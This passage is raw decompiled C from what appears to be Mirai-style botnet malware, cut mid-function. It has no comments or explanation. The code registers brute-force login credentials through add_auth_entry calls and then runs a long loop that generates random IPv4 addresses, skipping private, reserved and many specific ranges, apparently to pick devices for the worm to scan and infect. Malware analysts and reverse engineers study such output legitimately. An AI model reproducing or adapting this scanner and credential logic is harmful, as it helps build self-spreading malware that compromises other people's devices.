  add_auth_entry(iVar7,iVar7,10);
  add_auth_entry(iVar7,DAT_00017834 + 0x1727c,9);
  add_auth_entry(iVar7,DAT_00017838 + 0x17290,0xe);
  add_auth_entry(iVar7,DAT_0001783c + 0x172a4,0xf);
  add_auth_entry(DAT_00017840 + 0x172b0,DAT_00017840 + 0x172b0,0xf);
  add_auth_entry(DAT_00017848 + 0x172d0,DAT_00017844 + 0x172cc,0xd);
  add_auth_entry(DAT_0001784c + 0x172e4,iVar36,6);
  add_auth_entry(DAT_00017850 + 0x172f0,DAT_00017850 + 0x172f0,8);
  add_auth_entry(DAT_00017854 + 0x1730c,iVar36,3);
  uVar2 = DAT_0001785c;
  uVar10 = DAT_00017858;
  do {
    iVar34 = *(int *)(DAT_00017860 + 0x1734c);
    if (iVar34 != local_764) {
      local_6c0 = 0;
      do {
        local_614.sa_family = 0;
        local_614.sa_data[0] = '\0';
        local_614.sa_data[1] = '\0';
        local_614.sa_data[2] = '\0';
        local_614.sa_data[3] = '\0';
        local_614.sa_data[4] = '\0';
        local_614.sa_data[5] = '\0';
        local_614.sa_data[7] = '\0';
        local_614.sa_data[10] = '\0';
        local_614.sa_data[0xb] = '\0';
        local_614.sa_data[0xc] = '\0';
        local_614.sa_data[0xd] = '\0';
        uVar4 = rand_next();
        iVar7 = DAT_00017880;
        iVar36 = *piVar28;
        *(undefined2 *)(DAT_00017880 + 0x178e4) = uVar4;
        *(int *)(iVar7 + 0x178ec) = iVar36;
LAB_000178e4:
        do {
          uVar14 = rand_next();
          uVar42 = uVar14 & 0xff;
        } while (uVar42 == 0 || uVar42 == 0x7f);
        bVar65 = false;
        if (uVar42 < 0x39) {
          if (uVar42 < 0x1c) {
            if (uVar42 - 3 < 0x18) {
              uVar15 = uVar2 >> uVar42;
              goto joined_r0x00018458;
            }
          }
          else {
            uVar15 = uVar10 >> (uVar42 - 0x1c & 0xff);
joined_r0x00018458:
            if ((uVar15 & 1) != 0) goto LAB_000178e4;
          }
          uVar15 = uVar14 >> 8 & 0xff;
          bVar60 = uVar15 == 0x50;
          bVar61 = uVar15 == 0x62;
          bVar62 = uVar15 == 0x9a;
        }
        else {
          if ((uVar42 == 0x89) || ((uVar42 + 0x2a & 0xff) < 2)) goto LAB_000178e4;
          bVar65 = uVar42 == 0xc0;
          uVar15 = uVar14 >> 8 & 0xff;
          if (uVar15 == 0xa8 && bVar65) goto LAB_000178e4;
          bVar60 = uVar15 == 0x50;
          bVar61 = uVar15 == 0x62;
          bVar62 = uVar15 == 0x9a;
          if (uVar42 == 0x92 && (bVar62 || (bVar61 || (uVar15 == 0x11 || bVar60))))
          goto LAB_000178e4;
        }
        bVar39 = uVar42 == 0x92;
        bVar63 = uVar42 == 0x93;
        if ((uVar15 == 0x9f && bVar63) || (uVar42 == 0x94 && uVar15 == 0x72)) goto LAB_000178e4;
        bVar50 = uVar15 == 0xc4;
        if (uVar42 == 0x96 &&
            ((uVar15 - 0x7d & 0xf7) == 0 ||
            (bVar50 ||
            (uVar15 == 0xbe || (uVar15 == 0xb8 || (uVar15 == 0x90 || (uVar15 & 0xf7) == 0x95))))))
        goto LAB_000178e4;
        if (uVar42 == 0x98 && (uVar15 == 0x52 || uVar15 == 0xe5)) goto LAB_000178e4;
        if ((uVar42 == 0x9d && (uVar15 == 0xd9 || uVar15 == 0xca)) ||
           (uVar42 == 0xa1 && uVar15 == 0x7c)) goto LAB_000178e4;
        uVar44 = (uint)(uVar42 == 0xa2);
        uVar43 = uVar44;
        if (uVar15 != 0x20) {
          uVar43 = 0;
        }
        if ((uVar43 != 0) ||
           (bVar51 = uVar42 == 0x9b,
           bVar51 && (uVar15 == 0xb2 || (uVar15 == 0x9b || (uVar15 == 0x60 || uVar15 == 0x95)))))
        goto LAB_000178e4;
        uVar49 = (uint)(uVar42 == 0xa4);
        uVar43 = uVar49;
        if (uVar15 != 0x9e) {
          uVar43 = 0;
        }
        if (((uVar43 != 0) || (uVar42 == 0x9c && uVar15 == 9)) || (uVar15 == 0x2c && uVar42 == 0xa7)
           ) goto LAB_000178e4;
        uVar43 = (uint)(uVar15 == 0x44);
        if (uVar42 == 0xa8 && (uVar15 == 0x66 || (uVar15 == 0x44 || uVar15 == 0x55)))
        goto LAB_000178e4;
        uVar47 = (uint)(uVar15 == 0x3b);
        if (uVar42 != 0xcb) {
          uVar47 = 0;
        }
        if (((uVar47 != 0) || (uVar42 == 0xcc && uVar15 == 0x22)) ||
           (bVar52 = uVar42 == 0xcf, uVar15 == 0x1e && bVar52)) goto LAB_000178e4;
        bVar53 = uVar15 - 0x37 == 1;
        if (uVar15 - 0x37 < 2) {
          bVar53 = uVar42 == 0x75;
        }
        if (((bVar53) || (uVar15 == 0xeb && uVar42 == 0x50)) ||
           ((uVar15 == 0x78 && bVar52 || (uVar15 == 0x23 && uVar42 == 0xd1)))) goto LAB_000178e4;
        bVar54 = uVar42 == 0x40;
        bVar53 = uVar15 == 0x46 && bVar54;
        if (bVar53) goto LAB_000178e4;
        bVar55 = uVar42 == 0xac;
        bVar56 = 0xf < uVar15;
        bVar41 = bVar55 && bVar56;
        if (bVar55 && bVar56) {
          if (uVar15 < 0x20) goto LAB_000178e4;
          bVar58 = false;
          bVar41 = false;
LAB_00017d08:
          bVar59 = 0x3f < uVar15;
          bVar64 = uVar42 == 0x80 && 0x22 < uVar15;
          if (uVar42 != 0x80 || 0x22 >= uVar15) {
LAB_00019d5c:
            bVar64 = 0x22 < uVar15;
            if (uVar15 < 0x16 || uVar42 != 0x81) {
              bVar66 = 0x27 < uVar15 && uVar42 == 0x82;
              bVar40 = bVar59;
              if (0x27 >= uVar15 || uVar42 != 0x82) goto LAB_00019f0c;
              if (0xa7 < uVar15) {
LAB_00019df8:
                uVar47 = (uint)(uVar42 == 0x8a);
                local_76c = uVar47;
                if (uVar15 < 0xd) {
                  local_76c = 0;
                }
                if (local_76c == 0) {
LAB_00019f44:
                  local_758 = (uint)(uVar42 == 0x8b);
                  local_76c = local_758;
                  if (uVar15 < 0x1f) {
                    local_76c = 0;
                  }
                  if (local_76c == 0) goto LAB_00019fe4;
                  local_758 = uVar47;
                  local_764 = local_76c;
                  local_74c = local_76c;
                  if (0x8e < uVar15) {
LAB_00019e5c:
                    if (!(bool)(bVar64 & (uVar15 < 0x2b && bVar63))) goto LAB_00019e78;
                  }
                }
                else if (0xc1 < uVar15) {
                  local_74c = 0;
                  local_764 = local_76c;
                  local_758 = local_76c;
                  goto LAB_00019e34;
                }
              }
            }
            else if (uVar15 == 0xff) {
              bVar40 = true;
              goto LAB_00019d88;
            }
            goto LAB_000178e4;
          }
          if (uVar15 < 0xed) goto LAB_000178e4;
LAB_00017d38:
          bVar66 = uVar42 == 0x86 && 4 < uVar15;
          bVar40 = 4 < uVar15;
          if (bVar66) {
            if (0xea < uVar15) {
              local_76c = uVar15;
              if (uVar15 != 0) {
                local_76c = 1;
              }
              uVar47 = 0;
              local_758 = 0;
              goto LAB_00017d7c;
            }
            goto LAB_000178e4;
          }
LAB_00019d88:
          bVar66 = bVar40;
          local_76c = (uint)(uVar42 == 0x88);
          if (uVar15 < 0xb1) {
            local_76c = 0;
          }
          if (local_76c == 0) goto LAB_00019df8;
          if (uVar15 < 0xdf) goto LAB_000178e4;
          local_764 = (uint)(0x2c < uVar15);
          local_74c = 0;
          local_758 = 0;
LAB_00019cd8:
          bVar40 = 0x62 < uVar15 && uVar42 == 0x90;
          if (bVar40) {
            if (0xfc < uVar15) goto LAB_00017de8;
            goto LAB_000178e4;
          }
LAB_00019e34:
          bVar40 = 0xa4 < uVar15 && bVar39;
          if (0xa4 >= uVar15 || !bVar39) goto LAB_00019e5c;
          if (uVar15 == 0xa5) goto LAB_000178e4;
        }
        else {
          bVar40 = 0x3f < uVar15;
          bVar59 = uVar42 == 100 && bVar40;
          if (bVar59) {
            if (0x7e < uVar15) {
              bVar58 = false;
              goto LAB_00019d5c;
            }
            goto LAB_000178e4;
          }
          bVar58 = uVar42 == 0xa9;
          if (bVar58 && uVar15 == 0xfe) goto LAB_000178e4;
          bVar59 = uVar42 == 0xc6;
          bVar41 = 0x11 < uVar15 && bVar59;
          if (bVar41) {
            if (0x13 < uVar15) {
LAB_00019f0c:
              bVar64 = 0x22 < uVar15;
              bVar57 = 2 < uVar15;
              bVar66 = uVar42 == 0x83 && bVar57;
              bVar59 = bVar40;
              if (uVar42 != 0x83 || !bVar57) goto LAB_00019fb0;
              if (0xfa < uVar15) {
                if (uVar42 == 0x8a) {
                  uVar47 = 1;
                }
                else {
                  uVar47 = 0;
                }
                goto LAB_00019f44;
              }
            }
            goto LAB_000178e4;
          }
          bVar64 = 0x44 < uVar15 && bVar54;
          bVar41 = bVar59;
          if (0x44 >= uVar15 || !bVar54) goto LAB_00017d08;
          if (uVar15 < 0xe3) goto LAB_000178e4;
          bVar59 = bVar40;
          if (uVar15 < 3) {
            bVar57 = false;
          }
          else {
            bVar57 = true;
          }
LAB_00019fb0:
          bVar66 = bVar57;
          if (uVar42 != 0x84) {
            bVar66 = false;
          }
          if (!bVar66) goto LAB_00017d38;
          if (uVar15 < 0xfb) goto LAB_000178e4;
          local_758 = (uint)(uVar42 == 0x8b);
          uVar47 = 0;
LAB_00019fe4:
          local_76c = uVar15;
          if (uVar15 != 0) {
            local_76c = 1;
          }
          if (uVar42 == 0x8c) {
            local_764 = local_76c & 1;
          }
          else {
            local_764 = 0;
          }
          if (local_764 == 0) {
LAB_00017d7c:
            local_764 = (uint)(0x2c < uVar15);
            uVar45 = local_764;
            if (uVar42 != 0x8f) {
              uVar45 = 0;
            }
            if (uVar45 == 0) {
              local_74c = local_758;
              local_758 = uVar47;
              goto LAB_00019cd8;
            }
            if (uVar15 < 0xe9) goto LAB_000178e4;
            local_74c = local_758;
            local_764 = uVar45;
            local_758 = uVar47;
          }
          else {
            if (uVar15 < 0xcb) goto LAB_000178e4;
            local_74c = local_758;
            local_76c = local_764;
            local_758 = uVar47;
LAB_00019e78:
            if (uVar15 - 0x67 < 2 && bVar63) goto LAB_000178e4;
          }
          bVar40 = 0x66 < uVar15;
          if ((uVar15 + 0x58 & 0xff) < 2 && bVar63) goto LAB_000178e4;
LAB_00017de8:
          if ((uVar15 + 0x3a & 0xff) < 2 && bVar63) goto LAB_000178e4;
        }
        if (uVar15 < 0xee || !bVar63) {
          if (0x70 < uVar15 && uVar42 == 0x96) {
            if (0x72 < uVar15) goto LAB_00017e3c;
            goto LAB_000178e4;
          }
          if (0x96 < uVar15 && uVar42 == 0x98) {
            if (0x9a < uVar15) goto LAB_00019bb0;
            goto LAB_000178e4;
          }
          if (uVar15 < 0x15 || uVar42 != 0x99) {
            if (!(bool)(bVar66 & (uVar15 < 10 && bVar51))) goto LAB_00017e20;
            goto LAB_000178e4;
          }
          if (uVar15 < 0x20) goto LAB_000178e4;
LAB_0001a068:
          uVar47 = (uint)(uVar42 == 0x9e);
          uVar45 = uVar47;
          if (0x14 < uVar15) {
            uVar45 = 0;
          }
          if ((local_76c & uVar45) != 0) goto LAB_000178e4;
          if (uVar15 < 0xeb) {
            uVar47 = 0;
          }
          if (uVar47 == 0) {
            bVar63 = 0x77 < uVar15 && uVar42 == 0x9f;
            if (0x77 >= uVar15 || uVar42 != 0x9f) goto LAB_00017e68;
            if (uVar15 == 0x78) goto LAB_000178e4;
LAB_0001a0e4:
            bVar51 = uVar42 == 0xa3;
            uVar47 = uVar49;
            if (0x31 < uVar15) {
              uVar47 = 0;
            }
            if ((local_764 & uVar47) != 0) goto LAB_000178e4;
          }
          else {
            if (uVar15 < 0xf7) goto LAB_000178e4;
LAB_00017e68:
            bVar63 = uVar42 == 0x9f;
            if (uVar15 < 0x84 || uVar42 != 0xa0) goto LAB_00019bd4;
            if (uVar15 < 0x97) goto LAB_000178e4;
            bVar51 = false;
          }
          uVar47 = uVar49;
          if (uVar15 < 0xd9) {
            uVar47 = 0;
          }
          if (uVar47 == 0) goto LAB_00019bf8;
          if (uVar15 < 0xe9) goto LAB_000178e4;
          bVar58 = false;
LAB_00017eb8:
          bVar64 = uVar42 == 0x68;
          bVar53 = bVar56 && bVar64;
          if (!bVar56 || !bVar64) {
            local_75c = (uint)(uVar42 == 0xbc);
            uVar47 = local_75c;
            if (uVar15 != 0xa6) {
              uVar47 = 0;
            }
            bVar53 = bVar64;
            if (uVar47 == 0) {
LAB_0001996c:
              uVar47 = local_75c;
              if (uVar15 != 0xe2) {
                uVar47 = 0;
              }
              if (uVar47 == 0) goto LAB_00019984;
            }
            goto LAB_000178e4;
          }
          if (uVar15 < 0x1f) goto LAB_000178e4;
          if (uVar15 != 0xcb) {
            bVar63 = false;
          }
          if (bVar63) goto LAB_000178e4;
          local_75c = 0;
        }
        else {
          if (uVar15 != 0xff) goto LAB_000178e4;
LAB_00017e20:
          if (uVar15 - 0x4a < 0xf && bVar51) goto LAB_000178e4;
LAB_00017e3c:
          if (0xd4 < uVar15 && bVar51) {
            if (0xdd < uVar15) goto LAB_00017e68;
            goto LAB_000178e4;
          }
LAB_00019bb0:
          if (uVar15 < 0x96 || uVar42 != 0x9d) goto LAB_0001a068;
          if (uVar15 < 0x9a) goto LAB_000178e4;
          bVar63 = false;
LAB_00019bd4:
          if (0xdf < uVar15 && bVar54) {
            if (0xe2 < uVar15) {
              bVar51 = false;
LAB_00019bf8:
              if (uVar15 < 0xfc) {
                bVar58 = false;
              }
              bVar64 = bVar51;
              if (bVar58) {
LAB_00019c10:
                bVar51 = bVar64;
                if (uVar15 < 0xfe) goto LAB_000178e4;
                if (uVar42 == 0xcd) {
                  uVar47 = local_76c & 1;
                }
                else {
                  uVar47 = 0;
                }
                bVar58 = uVar42 == 199;
                if (uVar47 == 0) goto LAB_00019c9c;
              }
              else {
                bVar58 = uVar42 == 199;
                if (0x78 < uVar15 && bVar58) {
                  if (uVar15 < 0xfe) goto LAB_000178e4;
                  bVar53 = false;
                  bVar58 = 0x78 < uVar15 && bVar58;
                }
                else {
                  if (uVar42 == 0xcd) {
                    uVar47 = local_76c & 1;
                  }
                  else {
                    uVar47 = 0;
                  }
                  if (uVar47 == 0) goto LAB_00019c9c;
                  if (uVar15 < 0x76) goto LAB_000178e4;
                }
              }
              local_75c = (uint)(uVar42 == 0xbc);
              goto LAB_0001996c;
            }
            goto LAB_000178e4;
          }
          if ((uVar44 & local_764) != 0) {
            if (0x2e < uVar15) {
              bVar51 = false;
              goto LAB_00019bf8;
            }
            goto LAB_000178e4;
          }
          bVar51 = 0xcc < uVar15 && uVar42 == 0xa3;
          if (0xcc >= uVar15 || uVar42 != 0xa3) goto LAB_0001a0e4;
          if (uVar15 < 0xcf) goto LAB_000178e4;
          if (uVar15 < 0xfc) {
            bVar58 = false;
          }
          bVar64 = bVar58;
          if (bVar58) goto LAB_00019c10;
          bVar58 = false;
LAB_00019c9c:
          if (uVar15 < 0x3c || !bVar52) goto LAB_00017eb8;
          if (uVar15 < 0x3e) goto LAB_000178e4;
          local_75c = 0;
LAB_00019984:
          if (uVar15 != 0xcb) {
            bVar63 = false;
          }
          if (bVar63) goto LAB_000178e4;
          if (uVar15 != 0xf3) {
            uVar44 = 0;
          }
          if ((uVar44 != 0) || (uVar15 == 0x37 && uVar42 == 0x2d)) goto LAB_000178e4;
        }
        bVar63 = uVar42 == 0xb2;
        if ((bVar63 && uVar15 == 0x3e) || ((bool)(bVar53 & (uVar15 == 0xec || uVar15 == 0x83))))
        goto LAB_000178e4;
        bVar56 = uVar42 == 0x6b;
        if (bVar56 && uVar15 == 0xaa) goto LAB_000178e4;
        uVar44 = uVar43;
        if (uVar15 == 0xc5) {
          uVar44 = 1;
        }
        if (((local_758 & uVar44) != 0) || ((uVar15 == 0x3b & local_74c) != 0)) goto LAB_000178e4;
        uVar44 = uVar14 >> 0x10 & 0xff;
        local_72c = 0;
        if (uVar15 == 0xb9 && bVar39) {
          bVar39 = false;
          if ((uVar44 - 0x80 & 0xff) < 0x3f) goto LAB_000178e4;
LAB_00017fcc:
          bVar64 = bVar41;
          if (uVar15 != 0xd3) {
            bVar64 = false;
          }
          if (bVar64) {
            if (0x1e < uVar44 - 0x60) goto LAB_00018004;
            goto LAB_000178e4;
          }
LAB_000197e8:
          if ((bool)(bVar52 & bVar62)) {
            if (0x3e < (uVar44 + 0x40 & 0xff)) {
              bVar62 = false;
              goto LAB_0001980c;
            }
            goto LAB_000178e4;
          }
LAB_0001989c:
          bVar62 = uVar15 == 0x8b && uVar42 == 0x25;
          bVar64 = bVar39;
          if (bVar62) {
            if (0x1d < uVar44 - 1) goto LAB_000198cc;
            goto LAB_000178e4;
          }
LAB_00019a04:
          bVar62 = uVar42 == 0x25;
          bVar39 = bVar64;
          if (uVar15 != 0xcf || uVar42 != 0x43) goto LAB_00019ae0;
          if (uVar44 - 0x40 < 0x1f) goto LAB_000178e4;
LAB_00019a34:
          bVar52 = bVar54 && uVar15 == 0xed;
          if (bVar52) {
            if (10 < uVar44 - 0x20) {
              bVar64 = false;
              goto LAB_00019a70;
            }
            goto LAB_000178e4;
          }
LAB_00019b14:
          bVar52 = uVar15 == 0xed;
          bVar64 = uVar15 == 0x5c && uVar42 == 0xb9;
          if (bVar64) {
            if (2 < (uVar44 + 0x24 & 0xff)) {
              bVar57 = false;
              goto LAB_00019b5c;
            }
            goto LAB_000178e4;
          }
LAB_0001803c:
          bVar64 = uVar42 == 0xb9;
          bVar57 = bVar53;
          if (uVar15 != 0xee) {
            bVar57 = false;
          }
          if (bVar57) {
            if (0x3e < (uVar44 - 0x80 & 0xff)) {
              bVar57 = uVar42 == 0xd0;
              goto LAB_00018080;
            }
            goto LAB_000178e4;
          }
LAB_00019838:
          if (uVar15 != 0xde || uVar42 != 0xd1) goto LAB_000198f8;
          if (uVar44 - 1 < 0x1e) goto LAB_000178e4;
          bVar66 = false;
          bVar57 = bVar66;
LAB_0001974c:
          if (uVar42 == 0x6c && uVar15 == 0x3d) goto LAB_000178e4;
LAB_0001976c:
          bVar52 = uVar15 == 0x3d;
          if (uVar15 == 0x4c && uVar42 == 0x2d) goto LAB_000178e4;
LAB_00019784:
          bVar1 = bVar64;
          if (uVar15 != 0xb) {
            bVar1 = false;
          }
          if (bVar1) {
            if ((3 < (uVar44 + 0x70 & 0xff)) && ((!bVar52 || (2 < (uVar44 + 0x78 & 0xff)))))
            goto LAB_000180c8;
            goto LAB_000178e4;
          }
LAB_0001965c:
          if ((bool)(uVar15 == 0x38 & bVar64)) {
            if (1 < uVar44 - 0x15) goto LAB_000180c8;
            goto LAB_000178e4;
          }
          if (!(bool)(bVar64 & bVar52)) {
            if (!(bool)(uVar15 == 0x3e & bVar64)) goto LAB_000196bc;
            if (3 < (uVar44 + 0x45 & 0xff)) goto LAB_0001972c;
            goto LAB_000178e4;
          }
          if ((uVar44 + 0x78 & 0xff) < 3) goto LAB_000178e4;
LAB_000196bc:
          bVar52 = bVar66;
          if (uVar15 != 0x96) {
            bVar52 = false;
          }
          if (!bVar52) goto LAB_000180c8;
          if (uVar44 - 0x78 < 0x5f) goto LAB_000178e4;
LAB_000196dc:
          bVar54 = uVar42 == 0x4a;
          if (uVar15 == 0x5b && bVar54) {
            if (1 < uVar44 - 0x71) goto LAB_000195ec;
            goto LAB_000178e4;
          }
LAB_000180fc:
          if (uVar15 != 0xc9) {
            bVar54 = false;
          }
          bVar66 = bVar52;
          if (bVar54) {
            if (1 < uVar44 - 0x38) goto LAB_0001811c;
            goto LAB_000178e4;
          }
LAB_0001958c:
          local_72c = (uint)(uVar15 == 0xd1);
          if ((local_72c & local_75c) == 0) {
LAB_000195bc:
            uVar47 = local_75c;
            if (uVar15 != 0xa5) {
              uVar47 = 0;
            }
            if (uVar47 == 0) goto LAB_000195d4;
            goto LAB_000178e4;
          }
          local_72c = local_72c & local_75c;
          if (uVar44 - 0x30 < 5) goto LAB_000178e4;
        }
        else {
          bVar64 = uVar15 == 0x2f;
          bVar39 = (bool)(bVar64 & bVar51);
          if (bVar39) {
            if (uVar44 != 10) goto LAB_000197e8;
            goto LAB_000178e4;
          }
          if (uVar42 == 0xae && uVar15 == 0x8a) {
            if (0x7d < uVar44 - 1) goto LAB_0001989c;
            goto LAB_000178e4;
          }
          bVar39 = bVar65;
          if (uVar15 != 0xf1) {
            bVar39 = false;
          }
          if (bVar39) {
            if (0x7e < (uVar44 - 0x80 & 0xff)) goto LAB_00019a04;
            goto LAB_000178e4;
          }
          bVar57 = bVar41;
          if (uVar15 != 199) {
            bVar57 = false;
          }
          bVar39 = bVar64;
          if (!bVar57) goto LAB_00017fcc;
          if (uVar44 - 0x40 < 0x3f) goto LAB_000178e4;
LAB_00019ae0:
          bVar62 = uVar42 == 0x25;
          if (uVar15 == 0xcd && uVar42 == 0x43) {
            if (0x3e < (uVar44 - 0x80 & 0xff)) goto LAB_00019b14;
            goto LAB_000178e4;
          }
LAB_00018004:
          bVar62 = uVar42 == 0x25;
          if (uVar15 == 0xf0 && uVar42 == 0x50) {
            if (0xe < (uVar44 - 0x80 & 0xff)) {
              bVar52 = false;
              goto LAB_0001803c;
            }
            goto LAB_000178e4;
          }
LAB_0001980c:
          if (uVar42 == 0x52 && bVar50) {
            if (0xd < uVar44 - 1) {
              bVar64 = false;
              bVar52 = bVar64;
              goto LAB_00019838;
            }
            goto LAB_000178e4;
          }
LAB_000198cc:
          if (uVar42 != 0x5f || uVar15 != 0x55) goto LAB_00019a34;
          if (uVar44 - 8 < 0x37) goto LAB_000178e4;
          bVar52 = false;
          bVar64 = bVar52;
LAB_000198f8:
          bVar57 = uVar15 == 0xa7 && uVar42 == 0xd0;
          if (bVar57) {
            if (0x13 < (uVar44 + 0x18 & 0xff)) {
              bVar66 = false;
              goto LAB_0001976c;
            }
            goto LAB_000178e4;
          }
LAB_00019a70:
          bVar57 = uVar42 == 0xd0;
          bVar66 = uVar15 == 0x37 && uVar42 == 0x42;
          if (bVar66) {
            if (0x1e < (uVar44 - 0x80 & 0xff)) {
              bVar52 = false;
              goto LAB_00019784;
            }
            goto LAB_000178e4;
          }
LAB_00019b5c:
          bVar66 = uVar42 == 0x42;
          if (uVar15 == 0x3f && uVar42 == 0x2d) {
            if (0x7d < uVar44 - 1) {
              bVar52 = false;
              goto LAB_0001965c;
            }
            goto LAB_000178e4;
          }
LAB_00018080:
          bVar66 = uVar42 == 0x42;
          if (uVar42 != 0xd8) {
            bVar52 = false;
          }
          if (!bVar52) goto LAB_0001974c;
          if ((uVar44 - 0x80 & 0xff) < 0x1f) goto LAB_000178e4;
          bVar1 = bVar64;
          if (uVar15 != 0xb) {
            bVar1 = false;
          }
          bVar52 = uVar15 == 0x3d;
          if (!bVar1) goto LAB_0001965c;
LAB_000180c8:
          bVar52 = bVar66;
          if (uVar15 != 0x97) {
            bVar52 = false;
          }
          if (bVar52) {
            if (1 < (uVar44 + 0x77 & 0xff)) {
              if (uVar42 == 0x4a) {
                bVar54 = true;
              }
              else {
                bVar54 = false;
              }
              goto LAB_000180fc;
            }
            goto LAB_000178e4;
          }
          if (uVar15 == 0x5e && bVar54) {
            if (0x11 < (uVar44 + 0x13 & 0xff)) goto LAB_0001958c;
            goto LAB_000178e4;
          }
          if (uVar42 == 0x3f && uVar15 == 0xfb) {
            if (1 < uVar44 - 0x13) {
              local_72c = (uint)(uVar15 == 0xd1);
              goto LAB_000195bc;
            }
            goto LAB_000178e4;
          }
LAB_0001972c:
          bVar52 = bVar66;
          if (uVar42 != 0x46 || uVar15 != 0x2a) goto LAB_000196dc;
          if (uVar44 - 0x49 < 2) goto LAB_000178e4;
LAB_000195d4:
          bVar52 = bVar66;
          if (uVar42 == 0x95 && uVar15 == 0xca) goto LAB_000178e4;
LAB_000195ec:
          if (uVar42 != 0x97) {
            bVar60 = false;
          }
          if (bVar60) goto LAB_000178e4;
LAB_0001811c:
          if (uVar15 != 0x84) {
            uVar49 = 0;
          }
          bVar66 = bVar52;
          if (uVar49 != 0) goto LAB_000178e4;
        }
        if (((((uVar42 == 0xb0 && uVar15 == 0x1f) || (uVar15 == 0x72 && uVar42 == 0xa7)) ||
             (uVar15 - 0x20 < 2 && bVar63)) ||
            (((bool)((uVar15 & 0x7f) == 0x3b & bVar62) || (uVar42 == 0x2e && uVar15 == 0x69)))) ||
           ((uVar42 == 0x33 && (uVar15 == 0xff || uVar15 == 0xfe) ||
            ((uVar42 == 5 && (uVar15 == 0x27 || (uVar15 == 0x87 || bVar50)) ||
             (uVar42 == 0x5b && uVar15 == 0x86)))))) goto LAB_000178e4;
        if (uVar15 != 200) {
          bVar53 = false;
        }
        if (!bVar53) {
          if (uVar15 == 0x98 && bVar56) {
            if (0xe < uVar44 - 0x60) goto LAB_000192d0;
          }
          else if (uVar15 == 0xb5 && bVar56) {
            if (0x1c < (uVar44 + 0x60 & 0xff)) goto LAB_0001936c;
          }
          else if ((bool)(bVar55 & bVar61)) {
            if (0x1e < uVar44 - 0x40) goto LAB_000193ec;
          }
          else {
            if (uVar42 != 0xb8 || uVar15 != 0xaa) goto LAB_00018204;
            if (0xe < (uVar44 + 0x10 & 0xff)) {
LAB_00019478:
              bVar65 = bVar58;
              if (uVar15 != 0x74) {
                bVar65 = false;
              }
              if (bVar65) {
                if (6 < uVar44 - 0x70) goto LAB_0001949c;
              }
              else {
LAB_00018228:
                if ((bool)(uVar15 == 0xe5 & bVar58)) {
                  if (6 < (uVar44 + 8 & 0xff)) goto LAB_00018248;
                }
                else {
LAB_000192f4:
                  bVar65 = bVar58;
                  if (uVar15 != 0x24) {
                    bVar65 = false;
                  }
                  if (bVar65) {
                    if (2 < (uVar44 + 0x24 & 0xff)) goto LAB_0001931c;
                  }
                  else {
LAB_0001938c:
                    if (uVar15 != 0x3a) {
                      bVar58 = false;
                    }
                    if (!bVar58) goto LAB_00019410;
                    if (2 < (uVar44 + 0x48 & 0xff)) {
LAB_000193b4:
                      if (uVar42 != 0x62 || uVar15 != 0x8e) goto LAB_0001942c;
                      if (0xe < (uVar44 + 0x30 & 0xff)) {
LAB_00018280:
                        if (!(bool)(bVar59 & (uVar15 < 0x5f && uVar42 == 0x36))) {
                          if (uVar15 < 0x90 || uVar42 != 0x36) {
LAB_00019210:
                            if (7 < uVar15 - 0x34 || uVar42 != 0xd) goto LAB_00019234;
                          }
                          else if (uVar15 == 0xff) {
LAB_000182c0:
                            if (uVar15 != 0xac) {
                              bVar51 = false;
                            }
                            if (!bVar51) {
                              if (uVar15 < 0xf || uVar42 != 0x33) goto LAB_00019250;
                              if (uVar15 == 0xff) {
LAB_000182f0:
                                if (uVar15 < 0x5e || uVar42 != 0x17) {
LAB_0001926c:
                                  if (0x3d < uVar15 && bVar63) goto LAB_00018314;
LAB_00019284:
                                  if (uVar15 < 0xb6 || uVar42 != 0x6a) goto LAB_000194e4;
                                  if (0xbc < uVar15) {
LAB_000191bc:
                                    if (uVar42 != 0xc1 || uVar15 != 0xa4) goto LAB_000191c8;
                                  }
                                }
                                else if (0x6c < uVar15) {
LAB_00018314:
                                  if (uVar15 < 0x61 || uVar42 != 0x57) {
                                    uVar44 = (uint)(uVar42 == 0x56);
                                    if (uVar15 != 0xd0) {
                                      uVar44 = 0;
                                    }
                                    if ((uVar44 == 0) && ((uVar42 == 0x56 & local_72c) == 0))
                                    goto LAB_000191bc;
                                  }
                                  else if (0x62 < uVar15) {
LAB_00018338:
                                    if (((uVar43 & local_75c) == 0) &&
                                       (uVar42 != 0xe0 && (uVar42 != 0x4e || uVar15 != 0x2e)))
                                    goto LAB_00018368;
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
          goto LAB_000178e4;
        }
        if ((uVar44 - 0x80 & 0xff) < 0x1f) goto LAB_000178e4;
LAB_00018204:
        bVar61 = bVar65;
        if (uVar15 != 0x6f) {
          bVar61 = false;
        }
        if (bVar61) {
          if (0xe < (uVar44 - 0x80 & 0xff)) goto LAB_00018228;
          goto LAB_000178e4;
        }
LAB_000192d0:
        bVar61 = bVar65;
        if (uVar15 != 0xfc) {
          bVar61 = false;
        }
        if (bVar61) {
          if (0xe < (uVar44 + 0x30 & 0xff)) goto LAB_000192f4;
          goto LAB_000178e4;
        }
LAB_0001936c:
        if (uVar15 != 0x28) {
          bVar65 = false;
        }
        if (bVar65) {
          if (2 < uVar44 - 0x38) goto LAB_0001938c;
          goto LAB_000178e4;
        }
LAB_000193ec:
        if (uVar15 != 8) {
          bVar41 = false;
        }
        if (!bVar41) goto LAB_00019478;
        if (uVar44 - 0x51 < 0xe) goto LAB_000178e4;
LAB_00019410:
        if (uVar42 == 0xce && uVar15 == 0xdc) {
          if ((uVar44 + 0x54 & 0xff) < 3) goto LAB_000178e4;
LAB_0001942c:
          if (0x13 < uVar15 && bVar56) {
            if (0x17 < uVar15) goto LAB_00018280;
            goto LAB_000178e4;
          }
        }
        else {
LAB_0001949c:
          bVar65 = bVar57;
          if (uVar15 != 0x4e) {
            bVar65 = false;
          }
          if (bVar65) {
            if (2 < uVar44 - 0x28) goto LAB_0001942c;
            goto LAB_000178e4;
          }
LAB_00018248:
          if (uVar15 != 0x5d) {
            bVar57 = false;
          }
          if (bVar57) {
            if (uVar44 == 0xc0) goto LAB_000178e4;
          }
          else {
LAB_0001931c:
            if (uVar15 != 0x47) {
              bVar66 = false;
            }
            if (!bVar66) goto LAB_000193b4;
            if ((uVar44 + 0x10 & 0xff) < 0xf) goto LAB_000178e4;
          }
          if (0x13 < uVar15 && bVar56) goto LAB_00018280;
        }
        if (0x9e < uVar15 && uVar42 == 0x23) {
          if (0xb6 < uVar15) goto LAB_00019210;
          goto LAB_000178e4;
        }
        uVar49 = (uint)(uVar42 == 0x34);
        uVar47 = uVar49;
        if (0x5e < uVar15) {
          uVar47 = 0;
        }
